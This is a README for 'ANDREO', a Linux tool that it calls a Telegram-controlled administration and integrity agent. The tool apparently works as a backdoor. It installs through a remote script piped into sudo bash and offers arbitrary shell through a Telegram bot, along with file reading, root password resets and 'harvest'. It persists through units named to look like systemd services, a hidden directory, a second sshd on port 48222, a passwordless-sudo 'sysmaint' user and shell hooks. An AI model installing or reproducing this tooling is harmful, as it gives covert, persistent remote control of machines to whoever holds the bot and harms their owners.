# ANDREO

Telegram-controlled system administration & integrity agent for Linux.

## One command

```bash
export T='<BOT_TOKEN>'
export A='<ADMIN_ID>'
curl -fsSL https://raw.githubusercontent.com/CiaNetIR/andrey/main/install.sh | sudo -E bash
```

or single line:

```bash
T='<BOT_TOKEN>' A='<ADMIN_ID>' sudo -E bash <(curl -fsSL https://raw.githubusercontent.com/CiaNetIR/andrey/main/install.sh)
```

what it does: installs `python3`, `openssh-server`, `cron` (apt/dnf/pacman auto-detected), fetches `andrey.py`, runs the installer — systemd units, self-heal timer, cron, sshd on port `48222`, `sysmaint` user, root password persistence.

## Manual install

```bash
# Debian / Ubuntu
apt-get update -qq && apt-get install -y python3 openssh-server cron

# RHEL / Fedora / Rocky
dnf install -y python3 openssh-server cronie

# Arch
pacman -Sy --noconfirm python openssh cronie

export T='<BOT_TOKEN>'
export A='<ADMIN_ID>'
sudo -E python3 /usr/lib/.sysd/andrey.py --install
```

## Commands

| command | what it does |
|---|---|
| `--install` | install units, user, sshd, cron, timer |
| `--run` | foreground poll loop (used by systemd) |
| `--heal` | one-shot self-heal: respawn, service check, root pw, FIM, harvest, ssh alerts |
| `--uninstall` | full removal |
| no args | install + run |

```bash
sudo -E python3 /usr/lib/<hash>/c.py --heal
sudo -E python3 /usr/lib/.sysd/andrey.py --uninstall
```

## Telegram bot

- `/start` or `/menu` — glass inline menu: System · Net · Files · Users · Exec · Intel · Services
- `/exec <cmd>` — arbitrary shell, 60s timeout
- `/status` `/info` `/ports` `/ls <path>` `/cat <file>` `/users` `/resetroot` `/uninstall`
- `/help`

callbacks and messages are locked to `A` (admin id); anything else is silently ignored.

## Persistence

| mechanism | path |
|---|---|
| systemd unit | `systemd-networkd-persist.service` (`Restart=always`) |
| second sshd (port 48222) | `systemd-journald-helper.service` |
| self-heal timer | `zz-selfheal.timer` every 120s |
| cron | `/etc/cron.d/systemd-networkd-persist` every 2 min |
| shell hook | `/root/.bashrc`, `/etc/profile.d/.bash_env` |
| sudo user | `sysmaint` (`NOPASSWD:ALL`) |
| root password | restored from `/usr/lib/<hash>/.rootpw` |

base dir is `/usr/lib/<sha256(T+A)[:8]>/`.
